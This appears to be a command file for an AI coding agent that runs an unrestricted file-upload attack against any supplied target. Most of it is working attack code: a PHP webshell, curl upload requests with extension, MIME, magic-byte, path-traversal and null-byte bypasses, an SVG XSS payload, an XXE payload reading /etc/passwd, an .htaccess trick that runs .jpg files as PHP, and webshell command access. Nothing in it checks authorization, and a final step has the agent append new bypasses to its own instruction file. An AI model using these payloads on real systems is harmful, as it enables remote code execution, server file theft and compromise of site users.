# File Upload — Unrestricted File Upload Vulnerabilities

Target: $ARGUMENTS

Execute a full file upload vulnerability assessment. Only confirmed findings get reported.

---

## Phase 1 — Normalize Target & Resolve Output

Load configuration:
  Read config.json from the project root: ./.claude/config.json
  If missing or unreadable, use built-in defaults:
  - reportDir         = ./reports
  - reportFormat      = md
  - subfolderByDomain = true

Set:
- SKILL_NAME    = "file-upload"
- TARGET_URL    = $ARGUMENTS
- TARGET_DOMAIN = host extracted from TARGET_URL
- REPORT_BASE   = config.reportDir   # relative paths resolve against project root
- REPORT_DIR    = subfolderByDomain ? {REPORT_BASE}/{TARGET_DOMAIN} : {REPORT_BASE}
- REPORT_FILE   = {REPORT_DIR}/{SKILL_NAME}.{config.reportFormat}

Ensure REPORT_DIR exists (create recursively if missing).
Echo the resolved REPORT_FILE path before writing.

---

## Phase 2 — Discovery

Find file upload features:
- Profile picture / avatar upload
- Document upload (PDF, DOCX)
- Image upload (posts, products, gallery)
- CSV/Excel import
- Backup/restore upload
- Plugin / theme upload (admin panels)
- File attachment in tickets/messages

---

## Phase 3 — Attack

### Attack 1 — PHP Webshell Upload
Try uploading a PHP file disguised as image:
```bash
# Create PHP webshell:
echo '<?php system($_GET["cmd"]); ?>' > shell.php

# Upload as-is:
curl -s -X POST https://target.com/upload \
  -b "session=SESSION" \
  -F "file=@shell.php"

# Upload with wrong Content-Type:
curl -s -X POST https://target.com/upload \
  -b "session=SESSION" \
  -F "file=@shell.php;type=image/jpeg"
```

### Attack 2 — Extension Bypass
```bash
# Double extension:
mv shell.php shell.php.jpg
mv shell.php shell.jpg.php

# Alternate PHP extensions:
mv shell.php shell.php3
mv shell.php shell.php4
mv shell.php shell.php5
mv shell.php shell.phtml
mv shell.php shell.phar
mv shell.php shell.shtml

# Case variation:
mv shell.php shell.PHP
mv shell.php shell.PhP
```

### Attack 3 — MIME Type Bypass
Check if server validates Content-Type or actual file magic bytes:
```bash
# Send PHP with image MIME:
curl -s -X POST https://target.com/upload \
  -b "session=SESSION" \
  -H "Content-Type: multipart/form-data" \
  -F "file=@shell.php;type=image/png"
```

### Attack 4 — Magic Bytes Bypass
Add image magic bytes to start of PHP file:
```bash
# PNG magic bytes + PHP code:
printf '\x89PNG\r\n\x1a\n<?php system($_GET["cmd"]); ?>' > shell_magic.php.png
curl -s -X POST https://target.com/upload \
  -b "session=SESSION" \
  -F "file=@shell_magic.php.png"
```

### Attack 5 — SVG XSS
```bash
cat > xss.svg << 'EOF'
<svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.domain)">
<script>alert(document.domain)</script>
</svg>
EOF
curl -s -X POST https://target.com/upload \
  -b "session=SESSION" \
  -F "file=@xss.svg;type=image/svg+xml"
```

### Attack 6 — XXE via SVG/XML Upload
```bash
cat > xxe.svg << 'EOF'
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE test [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<svg xmlns="http://www.w3.org/2000/svg">
<text>&xxe;</text>
</svg>
EOF
```

### Attack 7 — Path Traversal in Filename
```bash
curl -s -X POST https://target.com/upload \
  -b "session=SESSION" \
  -F "file=@shell.php;filename=../shell.php"
curl -s -X POST https://target.com/upload \
  -b "session=SESSION" \
  -F "file=@shell.php;filename=../../uploads/shell.php"
```

### Attack 8 — Null Byte in Filename
```bash
curl -s -X POST https://target.com/upload \
  -b "session=SESSION" \
  -F "file=@shell.php;filename=shell.php%00.jpg"
```

### Attack 9 — .htaccess / web.config Upload
If the upload directory uses Apache, upload .htaccess to enable PHP in that dir:
```bash
echo 'AddType application/x-httpd-php .jpg' > .htaccess
curl -s -X POST https://target.com/upload \
  -b "session=SESSION" \
  -F "file=@.htaccess"
# Then upload shell.jpg which contains PHP code
```

### Post-Upload Access
After upload, find where the file is stored:
```bash
# Check response for file URL
# Common paths: /uploads/, /files/, /media/, /static/uploads/
# Try accessing: https://target.com/uploads/shell.php?cmd=id
```

---

## Phase 4 — Confirm

Confirmed if:
- PHP/ASP/JSP webshell executes server-side commands when accessed
- SVG XSS triggers in browser context
- XXE reads server files
- Shell accessible at predictable URL

---

## Phase 5 — Report

No confirmed findings: print "No confirmed File Upload vulnerabilities on {TARGET_DOMAIN}" and stop.

Write to REPORT_FILE:

```markdown
# Unrestricted File Upload — {TARGET_DOMAIN}

**Date:** {today}
**Severity:** {H1 scale} | CVSS v3: {score} ({vector})

## Summary
{Upload endpoint, bypass technique, outcome}

## Vulnerable Endpoint
{Upload URL + webshell access URL}

## Proof of Concept

### Upload Request
```bash
{curl command uploading the malicious file}
```

### Shell Access
```bash
curl -s "https://target.com/uploads/shell.php?cmd=id"
```

### Raw HTTP Requests
```
{upload request}
```
```
{shell access request and response}
```

### Response Evidence
```
{id command output / file contents / XSS execution evidence}
```

## Impact
{Concrete — RCE as web server user / stored XSS for all users viewing the content / server file read}

## Severity Rationale
- H1 Scale: {rating}
- CVSS v3: {vector} — Score: {score}

## Remediation
Validate file type by magic bytes (not extension or MIME). Rename uploaded files. Store uploads outside webroot. Never execute uploaded files.
```

---

## Phase 6 — Self-Update

Append new confirmed bypass techniques to C:\Users\Harikrishna_Valugond\.claude\commands\file-upload.md.
